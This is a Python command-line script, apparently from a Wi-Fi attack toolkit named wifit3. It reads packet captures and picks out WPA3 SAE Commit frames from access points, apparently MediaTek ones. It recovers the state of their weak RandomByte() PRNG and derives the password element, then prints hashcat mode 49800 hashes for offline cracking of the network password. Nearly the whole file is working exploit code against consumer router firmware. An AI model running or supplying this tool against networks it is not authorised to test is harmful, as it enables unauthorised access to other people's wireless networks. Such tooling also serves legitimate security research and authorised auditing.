"""Print a hashcat -m 49800 line (SAE*01*) for each MediaTek AP whose SAE Commit used MediaTek's weak
RandomByte() PRNG. Reads pcap and pcapng files, also gzip-compressed, and directories of them.

Needs hashcat mode 49800 (https://github.com/hashcat/hashcat/pull/5215). hashcat v8.1.0 and older don't have it.

Run from the wifit3 directory. Details: scripts/sae/README.md"""
import argparse
import gzip
import os
import sys
import zlib
from pathlib import Path
from typing import Optional

from rich.console import Console
from rich.progress import MofNCompleteColumn, Progress

from wifit3.crack.sae import P256_PRIME, Point, curve_y_squared, pwe_from_commit
from wifit3.crack.state_search import rand_and_mask, recover_state
from wifit3.dot11.packet import AuthPacket, BeaconPacket, ProbeResponsePacket
from wifit3.dot11.parser import WlanFrameParser
from wifit3.dot11.sae import PweMethod, SaeCommit, parse_sae_commit, sae_commit_group
from wifit3.models.access_point import MEDIATEK_CHIPSET
from wifit3.persist.pcap import PCAP_MAGIC, PCAP_MAGIC_NANOSECONDS, PCAPNG_SECTION_HEADER_BLOCK, pcap_frames
from wifit3.persist.sae_capture import hc49800_line

GZIP_MAGIC = b"\x1f\x8b"
CAPTURE_MAGICS = (PCAP_MAGIC.to_bytes(4, "little"), PCAP_MAGIC.to_bytes(4, "big"),
                  PCAP_MAGIC_NANOSECONDS.to_bytes(4, "little"), PCAP_MAGIC_NANOSECONDS.to_bytes(4, "big"),
                  PCAPNG_SECTION_HEADER_BLOCK.to_bytes(4, "little"))


def recover_pwe(commit: SaeCommit) -> Optional[Point]:
    """The PWE of an AP's Commit whose scalar came from MediaTek's RandomByte() PRNG, else None."""
    if (commit.element_x >= P256_PRIME or commit.element_y >= P256_PRIME
            or commit.element_y * commit.element_y % P256_PRIME != curve_y_squared(commit.element_x)):
        return None
    state = recover_state(commit.scalar)
    if state is None:
        return None
    _, mask = rand_and_mask(state)
    return pwe_from_commit(mask, (commit.element_x, commit.element_y))


def read_capture(path: Path) -> Optional[bytes]:
    """The pcap or pcapng in ``path``, decompressed if gzipped; None for any other file."""
    with path.open("rb") as file:
        gzipped = file.read(2) == GZIP_MAGIC
    if gzipped:
        capture_file = gzip.open(path)
    else:
        capture_file = path.open("rb")
    with capture_file:
        if capture_file.read(4) not in CAPTURE_MAGICS:
            return None
        capture_file.seek(0)
        return capture_file.read()


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("paths", nargs="+", type=Path, metavar="PATH",
                        help="pcap/pcapng files, any extension (gzip supported), or the directory to search recursively")
    parser.add_argument("-o", dest="output_path", type=Path, metavar="OUTFILE",
                        help="append the lines to OUTFILE instead of printing them")
    parser.add_argument("--any-chipset", action="store_true",
                        help="also search APs that are not MediaTek (up to 2 state searches, ~0.2 s each, per AP)")
    args = parser.parse_args()

    missing_paths = [path for path in args.paths if not path.exists()]
    if missing_paths:
        sys.exit("Not found:\n" + "\n".join(str(path) for path in missing_paths))
    if args.output_path is not None:
        if not args.output_path.parent.is_dir():
            sys.exit(f"OUTFILE directory not found: {args.output_path.parent}")
        if args.output_path.is_dir():
            sys.exit(f"OUTFILE is a directory: {args.output_path}")
        if args.output_path.exists() and not os.access(args.output_path, os.W_OK):
            sys.exit(f"OUTFILE not writable: {args.output_path}")

    capture_paths: list[Path] = []
    for path in args.paths:
        if path.is_dir():
            for file_path in sorted(path.rglob("*")):
                if file_path.is_file():
                    capture_paths.append(file_path)
        else:
            capture_paths.append(path)

    stderr_console = Console(stderr=True)
    capture_file_count = 0
    frame_count = 0
    ssid_bytes_by_bssid: dict[str, bytes] = {}
    chipset_by_bssid: dict[str, str] = {}
    sae_commit_bssids: set[str] = set()
    group_19_bssids: set[str] = set()
    commits_by_bssid: dict[str, list[tuple[float, SaeCommit]]] = {}
    with Progress(*Progress.get_default_columns(), MofNCompleteColumn(), console=stderr_console, transient=True,
                  disable=not stderr_console.is_terminal) as progress:
        for capture_path in progress.track(capture_paths, description="Reading"):
            try:
                data = read_capture(capture_path)
            except (OSError, EOFError, zlib.error, MemoryError) as error:
                progress.console.print(f"skipped {capture_path}: {error}", markup=False, highlight=False,
                                       soft_wrap=True)
                continue
            if data is None:
                continue
            capture_file_count += 1
            for frame, timestamp in pcap_frames(data):
                frame_count += 1
                packet = WlanFrameParser.parse_80211_frame(frame, 0)
                if isinstance(packet, (BeaconPacket, ProbeResponsePacket)):
                    if packet.ssid is not None and packet.ssid_bytes is not None:
                        ssid_bytes_by_bssid[packet.bssid] = packet.ssid_bytes
                    if packet.elements.chipset is not None:
                        chipset_by_bssid[packet.bssid] = packet.elements.chipset
                elif isinstance(packet, AuthPacket) and packet.source == packet.bssid:
                    if sae_commit_group(packet) is None:
                        continue
                    sae_commit_bssids.add(packet.bssid)
                    commit = parse_sae_commit(packet)
                    if commit is None:
                        continue
                    group_19_bssids.add(packet.bssid)
                    if commit.method == PweMethod.HUNT_AND_PECK:
                        commits_by_bssid.setdefault(packet.bssid, []).append((timestamp, commit))

        mediatek_aps = 0
        hashcat_lines: list[str] = []
        for bssid, ap_commits in progress.track(commits_by_bssid.items(), description="Recovering PRNG states"):
            if not args.any_chipset and chipset_by_bssid.get(bssid) != MEDIATEK_CHIPSET:
                continue
            mediatek_aps += 1
            ap_commits.sort(key=lambda timed_commit: timed_commit[0])
            commit = ap_commits[-1][1]
            pwe = recover_pwe(commit)  # try latest commit
            if pwe is None and len(ap_commits) > 1:
                commit = ap_commits[0][1]
                pwe = recover_pwe(commit)  # try oldest commit
            if pwe is None:
                continue
            hashcat_lines.append(hc49800_line(pwe[0], commit.sender, commit.receiver,
                                              ssid_bytes_by_bssid.get(bssid, b"")))

    if args.output_path is None:
        for hashcat_line in hashcat_lines:
            print(hashcat_line)
    elif hashcat_lines:
        try:
            with args.output_path.open("a", encoding="utf-8", newline="\n") as output_file:
                for hashcat_line in hashcat_lines:
                    output_file.write(f"{hashcat_line}\n")
        except OSError as error:
            sys.exit(f"OUTFILE not written: {error}")

    stats = [("APs that sent SAE Commits", len(sae_commit_bssids)),
             ("  using SAE Group 19", len(group_19_bssids)),
             ("  Hunting & Pecking", len(commits_by_bssid))]
    if not args.any_chipset:
        stats.append(("  MediaTek chipset", mediatek_aps))
    stats.append(("  PRNG state recovered", len(hashcat_lines)))
    print(f"Files read: {len(capture_paths):,}   Capture files: {capture_file_count:,}   Frames: {frame_count:,}\n",
          file=sys.stderr)
    for label, count in stats:
        print(f"{label:<28}{count:>6,}", file=sys.stderr)
        if count == 0:
            break
    if args.output_path is None:
        print(f"\nSAE*01 lines written: {len(hashcat_lines):,}", file=sys.stderr)
    else:
        print(f"\nSAE*01 lines saved to {args.output_path}: {len(hashcat_lines):,}", file=sys.stderr)


if __name__ == "__main__":
    main()
